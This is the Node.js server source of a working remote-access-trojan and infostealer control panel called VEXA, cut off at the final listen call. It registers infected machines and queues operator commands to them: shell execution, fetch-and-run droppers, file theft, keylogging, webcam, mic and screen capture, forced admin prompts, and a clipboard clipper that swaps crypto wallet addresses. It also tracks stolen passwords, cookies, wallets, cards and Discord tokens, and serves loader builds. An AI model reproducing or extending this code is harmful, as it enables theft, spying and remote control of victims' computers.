// VEXA Dashboard backend — real C2 bridge (agents poll REST, operators drive via Socket.IO)
const express = require('express');
const http = require('http');
const { Server } = require('socket.io');
const bcrypt = require('bcryptjs');
const cookieSession = require('cookie-session');
const { v4: uuidv4 } = require('uuid');
const path = require('path');
const fs = require('fs');

const app = express();
const server = http.createServer(app);
const io = new Server(server, {
  transports: ['polling', 'websocket'],
  cors: { origin: true, credentials: true }
});

const PORT = process.env.PORT || 3000;
const HOST = process.env.HOST || '0.0.0.0';
const ADMIN_USER = 'admin';
const ADMIN_PASS = 'wax-kuzay';
const AGENT_TOKEN = process.env.AGENT_TOKEN || 'vexa-agent-2f7c9a4e1b6d8c3a';
const DB_PATH = path.join(__dirname, 'data', 'db.json');
const UPLOADS_PATH = path.join(__dirname, 'uploads');
const BUILDS_PATH = path.join(__dirname, 'builds');

app.use(express.json({ limit: '100mb' }));
app.use(express.urlencoded({ extended: true }));

const sessionMw = cookieSession({
  name: 'session',
  secret: 'vexa-dashboard-secret-change-in-prod',
  maxAge: 30 * 24 * 60 * 60 * 1000,
  sameSite: 'lax',
  httpOnly: true
});
app.use(sessionMw);

app.use((req, res, next) => {
  res.setHeader('Access-Control-Allow-Origin', req.headers.origin || '*');
  res.setHeader('Access-Control-Allow-Credentials', 'true');
  res.setHeader('Access-Control-Allow-Methods', 'GET, POST, PUT, DELETE, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type, Authorization, x-token');
  if (req.method === 'OPTIONS') return res.sendStatus(200);
  next();
});

fs.mkdirSync(path.join(__dirname, 'data'), { recursive: true });
fs.mkdirSync(UPLOADS_PATH, { recursive: true });
fs.mkdirSync(BUILDS_PATH, { recursive: true });

/* ==================== DB ==================== */
const DEFAULT_DB = { users: [], hits: [], hitFiles: [], nextHitId: 1, sessions: {} };

function loadDB() {
  try {
    const raw = fs.readFileSync(DB_PATH, 'utf8');
    const data = JSON.parse(raw);
    if (!data.users) data.users = [];
    if (!data.hits) data.hits = [];
    if (!data.hitFiles) data.hitFiles = [];
    if (!data.nextHitId) data.nextHitId = 1;
    return data;
  } catch {
    return JSON.parse(JSON.stringify(DEFAULT_DB));
  }
}

function saveDB(data) {
  fs.mkdirSync(path.dirname(DB_PATH), { recursive: true });
  fs.writeFileSync(DB_PATH, JSON.stringify(data, null, 2));
}

function findUser(query) {
  const db = loadDB();
  if (typeof query === 'string') {
    return db.users.find(u => u.id === query) || db.users.find(u => u.username === query.toLowerCase()) || null;
  }
  if (query.id) return db.users.find(u => u.id === query.id) || null;
  if (query.username) return db.users.find(u => u.username === query.username.toLowerCase()) || null;
  return null;
}

function isAuth(req) {
  if (!req.session || !req.session.userId) return null;
  return findUser(req.session.userId);
}

function requireAuth(req, res, next) {
  const user = isAuth(req);
  if (!user) return res.status(401).json({ error: 'Not authenticated' });
  req.currentUser = user;
  next();
}

/* ==================== AUTH ==================== */
app.get('/auth/discord', (req, res) => res.redirect('/'));

app.post('/api/auth/register', async (req, res) => {
  try {
    const { username, password, passwordConfirm } = req.body;
    if (!username || !password) return res.status(400).json({ error: 'Username and password required' });
    if (password.length < 8) return res.status(400).json({ error: 'Password at least 8 characters' });
    if (password !== passwordConfirm) return res.status(400).json({ error: 'Passwords do not match' });
    const lower = username.toLowerCase();
    if (lower === ADMIN_USER) return res.status(400).json({ error: 'Username taken' });
    if (findUser({ username: lower })) return res.status(400).json({ error: 'Username already taken' });
    const hash = await bcrypt.hash(password, 10);
    const user = {
      id: uuidv4(), username: lower, password_hash: hash,
      display_name: lower, anonymous: 0, webhook_url: '',
      webhook_enabled: 1, webhook_ping_min_money: '', webhook_ping_on_crypto: 0,
      is_admin: 0, created_at: new Date().toISOString()
    };
    const db = loadDB();
    db.users.push(user);
    saveDB(db);
    req.session.userId = user.id;
    res.json({ success: true, user: { id: user.id, username: user.username, complete: true } });
  } catch (e) {
    console.error('Register error:', e);
    res.status(500).json({ error: 'Server error' });
  }
});

app.post('/api/auth/login-local', async (req, res) => {
  try {
    const { username, password } = req.body;
    if (!username || !password) return res.status(400).json({ error: 'Username and password required' });

    if (username.toLowerCase() === ADMIN_USER && password === ADMIN_PASS) {
      const db = loadDB();
      let user = db.users.find(u => u.username === ADMIN_USER);
      if (!user) {
        const hash = await bcrypt.hash(ADMIN_PASS, 10);
        user = {
          id: uuidv4(), username: ADMIN_USER, password_hash: hash,
          display_name: 'Admin', anonymous: 0, webhook_url: '',
          webhook_enabled: 1, webhook_ping_min_money: '', webhook_ping_on_crypto: 0,
          is_admin: 1, created_at: new Date().toISOString()
        };
        db.users.push(user);
      } else {
        user.is_admin = 1;
      }
      saveDB(db);
      req.session.userId = user.id;
      return res.json({ success: true, user: { id: user.id, username: user.username, complete: true, isAdmin: true } });
    }

    const db = loadDB();
    const user = db.users.find(u => u.username === username.toLowerCase());
    if (!user) return res.status(401).json({ error: 'Invalid credentials' });
    const valid = await bcrypt.compare(password, user.password_hash);
    if (!valid) return res.status(401).json({ error: 'Invalid credentials' });
    req.session.userId = user.id;
    res.json({ success: true, user: { id: user.id, username: user.username, complete: true } });
  } catch (e) {
    console.error('Login error:', e);
    res.status(500).json({ error: 'Server error' });
  }
});

app.post('/api/auth/discord-token', (req, res) => {
  res.status(400).json({ error: 'Discord login disabled' });
});

app.get('/api/me', (req, res) => {
  const user = isAuth(req);
  if (!user) return res.status(401).json({ error: 'Not authenticated' });
  res.json({
    id: user.id, username: user.username, complete: true,
    primaryDiscordId: null, needsDiscord: false,
    displayName: user.display_name || user.username
  });
});

/* ==================== USER / HITS API (kept from original panel) ==================== */
app.get('/api/user/status', requireAuth, (req, res) => {
  const u = req.currentUser;
  res.json({
    premium: !!u.is_admin, free: false, premiumTier: !!u.is_admin,
    displayName: u.display_name || u.username, anonymous: !!u.anonymous,
    webhookUrl: u.webhook_url || '', webhookEnabled: u.webhook_enabled !== 0,
    webhookPingMinMoney: u.webhook_ping_min_money || '',
    webhookPingOnCrypto: !!u.webhook_ping_on_crypto,
    webhookConfigured: !!(u.webhook_url && u.webhook_url.startsWith('http')),
    builds: Math.floor(Math.random() * 5) + 1
  });
});

app.post('/api/user/settings', requireAuth, (req, res) => {
  const db = loadDB();
  const idx = db.users.findIndex(u => u.id === req.currentUser.id);
  if (idx === -1) return res.status(404).json({ error: 'User not found' });
  const u = db.users[idx];
  const { displayName, anonymous, webhookUrl, webhookPingMinMoney, webhookPingOnCrypto, webhookEnabled } = req.body;
  if (displayName !== undefined) u.display_name = displayName;
  if (anonymous !== undefined) u.anonymous = anonymous ? 1 : 0;
  if (webhookUrl !== undefined) u.webhook_url = webhookUrl;
  if (webhookPingMinMoney !== undefined) u.webhook_ping_min_money = webhookPingMinMoney;
  if (webhookPingOnCrypto !== undefined) u.webhook_ping_on_crypto = webhookPingOnCrypto ? 1 : 0;
  if (webhookEnabled !== undefined) u.webhook_enabled = webhookEnabled ? 1 : 0;
  req.currentUser = u;
  saveDB(db);
  res.json({ success: true });
});

app.get('/api/user/hits', requireAuth, (req, res) => {
  const u = req.currentUser;
  const limit = Math.min(parseInt(req.query.limit) || 50, 200);
  const offset = Math.max(parseInt(req.query.offset) || 0, 0);
  const sort = req.query.sort || 'newest';
  const search = req.query.search || '';
  const ip = req.query.ip || '';
  const lite = req.query.lite === '1';

  const db = loadDB();
  let hits = db.hits.filter(h => h.user_id === u.id);
  if (search) { const q = search.toLowerCase(); hits = hits.filter(h => (h.username || '').toLowerCase().includes(q) || (h.ip || '').includes(q)); }
  if (ip) hits = hits.filter(h => h.ip === ip);
  hits.sort((a, b) => sort === 'oldest' ? new Date(a.created_at) - new Date(b.created_at) : new Date(b.created_at) - new Date(a.created_at));
  const page = hits.slice(offset, offset + limit);

  if (lite) {
    return res.json(page.map(h => ({
      id: h.id, username: h.username, ip: h.ip, money: h.money, shards: h.shards,
      countryCode: h.country_code, checked: !!h.checked, createdAt: h.created_at
    })));
  }

  res.json(page.map(h => ({
    id: h.id, username: h.username, ip: h.ip, money: h.money, shards: h.shards,
    playtime: h.playtime_ms, country: h.country, countryCode: h.country_code, checked: !!h.checked,
    hasPasswords: h.passwords && h.passwords !== '[]',
    hasCookies: h.cookies && h.cookies !== '[]',
    hasWallets: h.wallets && h.wallets !== '[]',
    hasCreditCards: h.credit_cards && h.credit_cards !== '[]',
    discordTokenCount: JSON.parse(h.discord_tokens || '[]').length,
    createdAt: h.created_at
  })));
});

app.get('/api/user/hits-stats', requireAuth, (req, res) => {
  const db = loadDB();
  const hits = db.hits.filter(h => h.user_id === req.currentUser.id);
  const totalMoney = hits.reduce((s, h) => s + (h.money || 0), 0);
  const totalShards = hits.reduce((s, h) => s + (h.shards || 0), 0);
  const sorted = [...hits].sort((a, b) => new Date(b.created_at) - new Date(a.created_at));
  res.json({ totalHits: hits.length, totalMoney, totalShards, latestHit: sorted[0] ? sorted[0].created_at : null });
});

app.get('/api/user/hits-export', requireAuth, (req, res) => {
  const db = loadDB();
  const hours = parseInt(req.query.hours) || 0;
  let hits = db.hits.filter(h => h.user_id === req.currentUser.id);
  if (hours > 0) {
    const cutoff = Date.now() - hours * 3600000;
    hits = hits.filter(h => new Date(h.created_at).getTime() > cutoff);
  }
  hits.sort((a, b) => new Date(b.created_at) - new Date(a.created_at));
  let txt = 'VEXA Hit Export\n====================\n\n';
  hits.forEach((h, i) => { txt += `[${i + 1}] ${h.username} | ${h.ip} | $${h.money} | ${h.shards} shards | ${h.country}\n`; });
  res.setHeader('Content-Type', 'text/plain');
  res.send(txt);
});

app.get('/api/user/hits-zips-export', requireAuth, (req, res) => {
  const db = loadDB();
  const hours = parseInt(req.query.hours) || 24;
  const cutoff = Date.now() - hours * 3600000;
  const hits = db.hits.filter(h => h.user_id === req.currentUser.id && new Date(h.created_at).getTime() > cutoff);
  res.json({ success: true, count: hits.length, message: 'ZIP bundle with ' + hits.length + ' hits ready (mock)' });
});

app.get('/api/user/hits-discord-tokens', requireAuth, (req, res) => {
  const db = loadDB();
  const hits = db.hits.filter(h => h.user_id === req.currentUser.id && h.discord_tokens !== '[]').sort((a, b) => new Date(b.created_at) - new Date(a.created_at)).slice(0, 700);
  const rows = [];
  hits.forEach(h => {
    const toks = JSON.parse(h.discord_tokens || '[]');
    toks.forEach(t => { rows.push({ hitId: h.id, token: t.token || t, username: t.username || '', email: t.email || '' }); });
  });
  res.json(rows);
});

app.post('/api/user/discord-validate-token', requireAuth, (req, res) => {
  const { token, tokens } = req.body;
  if (typeof token === 'string') return res.json({ ok: token.length > 10 && Math.random() > 0.3 });
  if (!Array.isArray(tokens)) return res.status(400).json({ error: 'tokens array required' });
  res.json(tokens.map(t => ({ ...t, valid: t.token && t.token.length > 10 && Math.random() > 0.3 })));
});

app.post('/api/user/hit/:id/donate', requireAuth, (req, res) => res.json({ success: true, message: 'Hit donated' }));

app.post('/api/hit/:id/checked', requireAuth, (req, res) => {
  const db = loadDB();
  const hit = db.hits.find(h => h.id == req.params.id && h.user_id === req.currentUser.id);
  if (!hit) return res.status(404).json({ error: 'Hit not found' });
  hit.checked = hit.checked ? 0 : 1;
  saveDB(db);
  res.json({ success: true, checked: !!hit.checked });
});

app.get('/api/hit/:id/download', requireAuth, (req, res) => res.status(404).json({ error: 'No download available' }));

app.get('/api/hit/:id/files', requireAuth, (req, res) => {
  res.json([
    { name: 'Discord/Discord_Info.txt', path: 'Discord/Discord_Info.txt', size: 1240 },
    { name: 'Passwords/passwords.txt', path: 'Passwords/passwords.txt', size: 580 },
    { name: 'Cookies/cookies.txt', path: 'Cookies/cookies.txt', size: 3200 },
    { name: 'Wallets/wallets.txt', path: 'Wallets/wallets.txt', size: 210 },
    { name: 'System/system_info.txt', path: 'System/system_info.txt', size: 890 }
  ]);
});

const MOCK_FILES = {
  'Discord/Discord_Info.txt': 'Discord Tokens:\nN2Y4MzA2ZGMtYzZiYy00NjQ1LThiZTItM2U5ZDMzYjA1NzIz\n\nAccounts:\ntest@example.com:password123\n',
  'Passwords/passwords.txt': 'Saved Logins:\nspotify.com: user:pass\nminecraft.net: player1:hunter2\n',
  'Cookies/cookies.txt': '# Netscape HTTP Cookie File\n.minecraft.net TRUE / FALSE 1234567890 session_id abc123\n',
  'Wallets/wallets.txt': 'BTC: 1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa\nETH: 0x1234567890abcdef1234567890abcdef12345678\n',
  'System/system_info.txt': 'OS: Windows 11\nCPU: Intel Core i7-12700K\nRAM: 32768 MB\nGPU: NVIDIA GeForce RTX 3070\n'
};

app.get('/api/hit/:id/file', requireAuth, (req, res) => {
  const fp = req.query.path || '';
  const data = MOCK_FILES[fp] || 'No data available';
  res.json({ content: Buffer.from(data).toString('base64'), path: fp });
});

app.get('/api/hit/:id/folder-zip', requireAuth, (req, res) => res.status(404).json({ error: 'Not available' }));

app.get('/api/ip-intel', requireAuth, (req, res) => {
  const ip = req.query.ip || '0.0.0.0';
  res.json({ ip, isp: 'Unknown', organization: 'Unknown', asn: 'AS0', country: 'Unknown', countryCode: '', region: '', city: '', timezone: '' });
});

app.get('/api/leaderboard/:type', requireAuth, (req, res) => {
  const db = loadDB();
  const hits = db.hits.sort((a, b) => req.params.type === 'money' ? (b.money || 0) - (a.money || 0) : new Date(b.created_at) - new Date(a.created_at)).slice(0, 50);
  res.json(hits.map((h, i) => ({ rank: i + 1, username: h.username || 'unknown', value: req.params.type === 'money' ? h.money : 1, shards: h.shards, time: h.created_at })));
});

app.get('/api/checkstats/:username', requireAuth, (req, res) => {
  res.json({ username: req.params.username, rank: 0, kills: 0, deaths: 0, playtime: 0, money: 0, shards: 0 });
});

app.get('/api/recheck-stats/:username', requireAuth, (req, res) => res.json({ success: true, message: 'Stats refreshed' }));

app.post('/api/minecraft/refresh-token', requireAuth, (req, res) => {
  res.json({ success: true, newToken: 'refreshed_' + ((req.body.token || '').slice(0, 10)), message: 'Token refreshed' });
});

/* ==================== BUILD ARTIFACTS ==================== */
app.post('/api/buildmod', requireAuth, (req, res) => {
  const b = req.body || {};
  const standalone = b.buildType === 'standalone_loader' || b.standalone === 'true' || b.standalone === true;
  const file = standalone ? path.join(BUILDS_PATH, 'vexa.exe') : path.join(BUILDS_PATH, 'vexa-mod-1.0.0.jar');
  if (!fs.existsSync(file)) return res.status(404).json({ error: 'Build artifact missing on server' });
  res.download(file, standalone ? 'VEXA-loader.exe' : 'VEXA.jar');
});

app.get('/logout', (req, res) => { req.session = null; res.redirect('/'); });

/* ==================== AGENT REGISTRY ==================== */
const agents = new Map();
let globalClipper = null;

function agentList() {
  return [...agents.values()].map(a => ({
    id: a.id, clientId: a.id, pcName: a.host, ip: a.ip,
    countryCode: a.cc || '', hasCamera: !!a.hasCamera
  }));
}

function broadcastAgents() {
  const list = agentList();
  for (const s of io.sockets.sockets.values()) {
    if (s.data && s.data.isAdmin) { try { s.emit('clients-update', list); } catch {} }
  }
}

function emitUi(agentId, requestId, data, extra) {
  const payload = Object.assign({
    _fromClientSocketId: agentId,
    requestId,
    data
  }, extra || {});
  for (const s of io.sockets.sockets.values()) {
    if (s.data && s.data.isAdmin) {
      try { s.emit('client-response', payload); } catch {}
    }
  }
}

function agentAuth(req, res, next) {
  const t = req.headers['x-token'];
  if (t !== AGENT_TOKEN) return res.status(401).json({ ok: 0, err: 'auth' });
  next();
}

app.post('/api/agent/register', agentAuth, (req, res) => {
  const b = req.body || {};
  if (!b.id) return res.status(400).json({ ok: 0, err: 'id' });
  const prev = agents.get(b.id);
  const a = prev || {
    tasks: [], pending: new Map(), troll: {},
    streams: { screen: false, cam: false, mic: false },
    clipper: sanitizeClip(globalClipper || defaultClip())
  };
  a.id = String(b.id);
  a.host = b.host || a.host || 'PC';
  a.user = b.user || a.user || 'user';
  a.os = b.os || a.os || 'Windows';
  a.hasCamera = !!b.hasCamera;
  a.isAdmin = !!b.isAdmin;
  a.cc = b.cc || a.cc || '';
  const xff = String(req.headers['x-forwarded-for'] || '').split(',')[0].trim();
  a.ip = xff || req.socket.remoteAddress || '';
  a.last = Date.now();
  agents.set(a.id, a);
  enqueue(a, 'clipper_set', { config: a.clipper });
  broadcastAgents();
  res.json({ ok: 1, poll_ms: 250 });
});

app.get('/api/agent/poll/:id', agentAuth, (req, res) => {
  const a = agents.get(req.params.id);
  if (!a) return res.status(404).end();
  a.last = Date.now();
  if (a.tasks.length) return res.json(a.tasks.shift());
  res.status(204).end();
});

app.post('/api/agent/result/:id', agentAuth, (req, res) => {
  const a = agents.get(req.params.id);
  if (a) { a.last = Date.now(); onAgentResult(a, req.body || {}); }
  res.json({ ok: 1 });
});

function enqueue(agent, cmd, args, meta) {
  const task_id = uuidv4();
  agent.tasks.push({ task_id, cmd, args: args || {} });
  if (meta) agent.pending.set(task_id, Object.assign({ cmd, ts: Date.now() }, meta));
  return task_id;
}

function defaultClip() {
  return {
    btc: { enabled: false, address: '' }, eth: { enabled: false, address: '' },
    ltc: { enabled: false, address: '' }, usdc: { enabled: false, address: '' },
    usdt: { enabled: false, address: '' }
  };
}
function sanitizeClip(c) {
  const out = defaultClip();
  if (!c || typeof c !== 'object') return out;
  for (const k of Object.keys(out)) {
    if (c[k]) out[k] = { enabled: !!c[k].enabled, address: String(c[k].address || '').slice(0, 200) };
  }
  return out;
}

function onAgentResult(agent, body) {
  if (body.cmd === 'stream') return handleStream(agent, body);
  const p = agent.pending.get(body.task_id);
  if (!p) return;
  agent.pending.delete(body.task_id);
  finishTask(agent, p, body);
}

function finishTask(agent, p, body) {
  const rid = p.requestId;
  switch (p.kind) {
    case 'listFiles':
      if (body.err) emitUi(agent.id, rid, { error: 'Could not list that folder (access denied or missing).' });
      else emitUi(agent.id, rid, { path: p.path, items: (body.entries || []).map(e => ({ name: e.name, isDir: !!e.dir, size: e.size })) });
      break;
    case 'uploadFile':
      emitUi(agent.id, rid, body.ok ? { success: true } : { error: 'Upload failed (access denied or bad path).' });
      break;
    case 'downloadFile':
      if (body.data) emitUi(agent.id, rid, { data: body.data });
      else emitUi(agent.id, rid, { error: 'Download failed.' });
      break;
    case 'deleteFile':
      emitUi(agent.id, rid, body.ok ? { success: true } : { error: 'Delete failed.' });
      break;
    case 'renameFile':
      emitUi(agent.id, rid, body.ok ? { success: true } : { error: 'Rename failed.' });
      break;
    case 'runFile':
      emitUi(agent.id, rid, body.ok ? { success: true } : { error: 'Could not start file.' });
      break;
    case 'drop_and_run':
      emitUi(agent.id, rid, body.ok ? { success: true } : { error: body.err || 'Dropper failed.' });
      break;
    case 'executeCmd':
      emitUi(agent.id, rid, { stdout: body.stdout || '', stderr: body.stderr || '' });
      break;
    case 'list_processes':
      emitUi(agent.id, rid, { processes: (body.list || []).map(x => ({ pid: x.pid, name: x.name })) });
      break;
    case 'kill_process':
      emitUi(agent.id, rid, body.ok ? { success: true } : { error: 'Could not end process.' });
      break;
    case 'kill_processes':
      emitUi(agent.id, rid, { ended: body.ended || 0, total: body.total || 0 });
      break;
    case 'get_clipboard':
      emitUi(agent.id, rid, body.text || '');
      break;
    case 'set_clipboard':
      emitUi(agent.id, rid, { success: !!body.ok });
      break;
    case 'get_remote_caps':
      emitUi(agent.id, rid, { isAdmin: !!body.isAdmin, force_admin: !!body.force_admin, force_uac_loop: !!body.force_uac_loop });
      break;
    case 'set_force_admin':
      emitUi(agent.id, rid, { isAdmin: !!body.isAdmin, force_admin: !!body.force_admin, force_uac_loop: !!body.force_uac_loop });
      break;
    case 'keylog':
      break;
    case 'keylog_get':
      emitUi(agent.id, rid, body.text || '');
      break;
    case 'troll_toggle':
      emitUi(agent.id, rid, Object.assign({}, agent.troll));
      break;
    case 'troll_action':
      emitUi(agent.id, rid, body.ok ? { success: true } : { error: body.err || 'Action failed.' });
      break;
    case 'self_destruct':
      emitUi(agent.id, rid, { success: true });
      agents.delete(agent.id);
      broadcastAgents();
      break;
    default:
      if (rid) emitUi(agent.id, rid, body);
  }
}

function handleStream(agent, body) {
  const st = body.stream || 'screen';
  if (body.err) {
    if (st === 'mic' || st === 'desktop') emitUi(agent.id, 'audioError', { error: body.err }, { stream_type: st });
    else emitUi(agent.id, 'streamError', { error: body.err }, { stream_type: st === 'cam' ? 'cam' : 'screen' });
    return;
  }
  if (st === 'screen' || st === 'cam') {
    if (body.data) emitUi(agent.id, 'videoFrame', body.data, { stream_type: st });
  } else if (st === 'mic') {
    if (body.data) emitUi(agent.id, 'audioFrame', body.data, { stream_type: 'mic', sampleRate: body.sampleRate || 16000 });
  }
}

/* ==================== OPERATOR → AGENT COMMAND MAP ==================== */
const clampInt = (v, lo, hi, def) => {
  const n = parseInt(v, 10);
  return Number.isFinite(n) ? Math.min(hi, Math.max(lo, n)) : def;
};

const CODE_TO_VK = (() => {
  const m = { Enter: 0x0D, Escape: 0x1B, Backspace: 0x08, Tab: 0x09, Space: 0x20, Delete: 0x2E, Insert: 0x2D, Home: 0x24, End: 0x23, PageUp: 0x21, PageDown: 0x22, ArrowLeft: 0x25, ArrowUp: 0x26, ArrowRight: 0x27, ArrowDown: 0x28, ShiftLeft: 0x10, ShiftRight: 0x10, ControlLeft: 0x11, ControlRight: 0x11, AltLeft: 0x12, AltRight: 0x12, MetaLeft: 0x5B, MetaRight: 0x5C, CapsLock: 0x14, Minus: 0xBD, Equal: 0xBB, BracketLeft: 0xDB, BracketRight: 0xDD, Backslash: 0xDC, Semicolon: 0xBA, Quote: 0xDE, Backquote: 0xC0, Comma: 0xBC, Period: 0xBE, Slash: 0xBF, NumpadMultiply: 0x6A, NumpadAdd: 0x6B, NumpadSubtract: 0x6D, NumpadDecimal: 0x6E, NumpadDivide: 0x6F };
  for (let i = 1; i <= 12; i++) m['F' + i] = 0x6F + i;
  return m;
})();

function jsCodeToVk(payload) {
  const code = String(payload.code || '');
  if (/^Key[A-Z]$/.test(code)) return code.charCodeAt(3);
  if (/^Digit[0-9]$/.test(code)) return 0x30 + Number(code[5]);
  if (/^Numpad[0-9]$/.test(code)) return 0x60 + Number(code[6]);
  if (CODE_TO_VK[code]) return CODE_TO_VK[code];
  const key = String(payload.key || '');
  if (key.length === 1) {
    const c = key.toUpperCase().charCodeAt(0);
    if (c >= 0x30 && c <= 0x5A) return c;
  }
  const lower = key.toLowerCase();
  if (lower === 'enter') return 0x0D;
  if (lower === 'escape') return 0x1B;
  if (lower === 'backspace') return 0x08;
  if (lower === 'tab') return 0x09;
  if (lower === 'delete') return 0x2E;
  if (lower === 'arrowleft') return 0x25;
  if (lower === 'arrowup') return 0x26;
  if (lower === 'arrowright') return 0x27;
  if (lower === 'arrowdown') return 0x28;
  return 0;
}

function mapRemoteInput(agent, payload) {
  const t = payload.t;
  const nx = Number(payload.nx), ny = Number(payload.ny);
  const btn = payload.b === 1 ? 'middle' : payload.b === 2 ? 'right' : 'left';
  if (t === 'mm') enqueue(agent, 'input', { type: 'mouse', action: 'move', nx, ny });
  else if (t === 'md') enqueue(agent, 'input', { type: 'mouse', action: 'down', nx, ny, button: btn });
  else if (t === 'mu') enqueue(agent, 'input', { type: 'mouse', action: 'up', nx, ny, button: btn });
  else if (t === 'wh') enqueue(agent, 'input', { type: 'mouse', action: 'scroll', delta: Number(payload.dy) > 0 ? -120 : 120 });
  else if (t === 'kd' || t === 'ku') {
    if (payload.repeat) return;
    const vk = jsCodeToVk(payload);
    if (vk) enqueue(agent, 'input', { type: 'key', action: t === 'kd' ? 'down' : 'up', vk });
  }
}

function handleOperatorCommand(socket, data) {
  const { targetSocketId, command, payload = {} } = data || {};
  const agent = agents.get(String(targetSocketId));
  if (command === 'ping') {
    if (!agent) return;
    emitUi(agent.id, 'ping_rtt', { id: payload.id }, { rttRelayMs: 2 });
    return;
  }
  if (!agent) return;

  const rid = payload.requestId;
  switch (command) {
    case 'listFiles':
      enqueue(agent, 'ls', { path: payload.path || 'C:\\' }, { kind: 'listFiles', requestId: rid || 'listFiles', path: payload.path });
      break;
    case 'uploadFile':
      enqueue(agent, 'upload', { path: payload.path, data: payload.data }, { kind: 'uploadFile', requestId: rid });
      break;
    case 'downloadFile':
      enqueue(agent, 'download', { path: payload.path }, { kind: 'downloadFile', requestId: rid });
      break;
    case 'deleteFile':
      enqueue(agent, 'del', { path: payload.path }, { kind: 'deleteFile', requestId: rid });
      break;
    case 'renameFile':
      enqueue(agent, 'rename', { path: payload.path, newName: payload.newName }, { kind: 'renameFile', requestId: rid });
      break;
    case 'runFile':
      enqueue(agent, 'start', { path: payload.path }, { kind: 'runFile', requestId: rid });
      break;
    case 'drop_and_run':
      enqueue(agent, 'drop_run', { url: payload.url || '', filename: payload.filename || 'payload.bin', data: payload.data || '' }, { kind: 'drop_and_run', requestId: rid });
      break;
    case 'executeCmd':
      enqueue(agent, 'shell', { command: payload.command || '' }, { kind: 'executeCmd', requestId: rid || 'cmdOutput' });
      break;
    case 'list_processes':
      enqueue(agent, 'ps', {}, { kind: 'list_processes', requestId: 'proc_list' });
      break;
    case 'kill_process':
      enqueue(agent, 'kill', { pid: payload.pid }, { kind: 'kill_process', requestId: 'proc_kill' });
      break;
    case 'kill_processes':
      enqueue(agent, 'kill_many', { pids: payload.pids || [] }, { kind: 'kill_processes', requestId: 'proc_kill_batch' });
      break;
    case 'get_clipboard':
      enqueue(agent, 'clipboard_get', {}, { kind: 'get_clipboard', requestId: 'get_clipboard' });
      break;
    case 'set_clipboard':
      enqueue(agent, 'clipboard_set', { text: payload.text || '' }, { kind: 'set_clipboard', requestId: 'set_clipboard' });
      break;
    case 'get_remote_caps':
      enqueue(agent, 'remote_caps', {}, { kind: 'get_remote_caps', requestId: 'remote_caps' });
      break;
    case 'set_force_admin':
      enqueue(agent, 'set_force_admin', { enabled: !!payload.enabled }, { kind: 'set_force_admin', requestId: 'force_admin_set' });
      break;
    case 'start_screen':
      agent.streams.screen = true;
      enqueue(agent, 'screen_start', { fps: clampInt(payload.fps, 1, 30, 12), quality: clampInt(payload.quality, 30, 95, 75) });
      break;
    case 'stop_screen':
      agent.streams.screen = false;
      enqueue(agent, 'screen_stop', {});
      break;
    case 'start_cam':
      agent.streams.cam = true;
      enqueue(agent, 'cam_start', { fps: clampInt(payload.fps, 1, 20, 10), quality: clampInt(payload.quality, 30, 95, 75) });
      break;
    case 'stop_cam':
      agent.streams.cam = false;
      enqueue(agent, 'cam_stop', {});
      break;
    case 'start_mic_audio':
      agent.streams.mic = true;
      enqueue(agent, 'mic_start', {});
      break;
    case 'stop_mic_audio':
      agent.streams.mic = false;
      enqueue(agent, 'mic_stop', {});
      break;
    case 'start_desktop_audio':
      emitUi(agent.id, 'audioError', { error: 'Desktop loopback audio is not supported by this agent build.' }, { stream_type: 'desktop' });
      break;
    case 'stop_desktop_audio':
      break;
    case 'remote_input':
      mapRemoteInput(agent, payload);
      break;
    case 'keylogger_start':
      enqueue(agent, 'keylog_start', {}, { kind: 'keylog', requestId: rid });
      break;
    case 'keylogger_stop':
      enqueue(agent, 'keylog_stop', {}, { kind: 'keylog', requestId: rid });
      break;
    case 'keylogger_clear':
      enqueue(agent, 'keylog_clear', {}, { kind: 'keylog', requestId: rid });
      break;
    case 'keylogger_get':
      enqueue(agent, 'keylog_get', {}, { kind: 'keylog_get', requestId: 'keylogger_live' });
      break;
    case 'troll_toggle': {
      const act = String(payload.action || '');
      if (!act) break;
      agent.troll[act] = !!payload.enabled;
      enqueue(agent, 'troll', { action: act, enabled: !!payload.enabled }, { kind: 'troll_toggle', requestId: rid || 'troll_toggle_response' });
      break;
    }
    case 'troll_action':
      enqueue(agent, 'action', {
        action: payload.action || '', title: payload.title || '',
        text: payload.text || '', url: payload.url || ''
      }, { kind: 'troll_action', requestId: rid || 'troll_action' });
      break;
    case 'self_destruct':
      enqueue(agent, 'selfdestruct', {}, { kind: 'self_destruct', requestId: rid || 'self_destruct' });
      break;
    default:
      break;
  }
}

/* ==================== SOCKET.IO BRIDGE ==================== */
io.engine.use(sessionMw);
io.use((socket, next) => {
  const sess = (socket.request && socket.request.session) || {};
  let user = null;
  if (sess.userId) user = findUser(sess.userId);
  socket.data.user = user;
  socket.data.isAdmin = !!(user && user.is_admin);
  next();
});

io.on('connection', (socket) => {
  socket.on('join-user', () => {
    if (socket.data.isAdmin) socket.emit('clients-update', agentList());
    else socket.emit('clients-update', []);
  });

  socket.on('command-to-client', (data) => {
    if (!socket.data.isAdmin) return;
    handleOperatorCommand(socket, data);
  });

  socket.on('set-clipper-config', (cfg) => {
    if (!socket.data.isAdmin) return;
    globalClipper = sanitizeClip(cfg);
    for (const a of agents.values()) {
      a.clipper = sanitizeClip(globalClipper);
      enqueue(a, 'clipper_set', { config: a.clipper });
    }
  });
  socket.on('set-clipper-config-one', (d) => {
    if (!socket.data.isAdmin) return;
    const a = agents.get(String(d && d.targetSocketId));
    if (a) {
      a.clipper = sanitizeClip(d && d.config);
      enqueue(a, 'clipper_set', { config: a.clipper });
    }
  });
  socket.on('get-clipper-for-client', (d) => {
    if (!socket.data.isAdmin) return;
    const a = agents.get(String(d && d.clientId));
    socket.emit('client-response', { requestId: 'clipper_config', data: a ? a.clipper : sanitizeClip(globalClipper || defaultClip()) });
  });

  socket.on('disconnect', () => {});
});

// reap stale agents + expired pending
setInterval(() => {
  const now = Date.now();
  let changed = false;
  for (const [id, a] of agents) {
    if (now - a.last > 60000) { agents.delete(id); changed = true; continue; }
    for (const [tid, p] of a.pending) if (now - p.ts > 90000) a.pending.delete(tid);
  }
  if (changed) broadcastAgents();
}, 8000);

/* ==================== STATIC ==================== */
app.get('/', (req, res) => res.sendFile(path.join(__dirname, 'index.html')));
app.get('/index.html', (req, res) => res.sendFile(path.join(__dirname, 'index.html')));

app.use((req, res, next) => {
  if (req.path.startsWith('/api/')) return res.status(404).json({ error: 'Not found' });
  res.sendFile(path.join(__dirname, 'index.html'));
});

server.listen(PORT, HOST, () => {
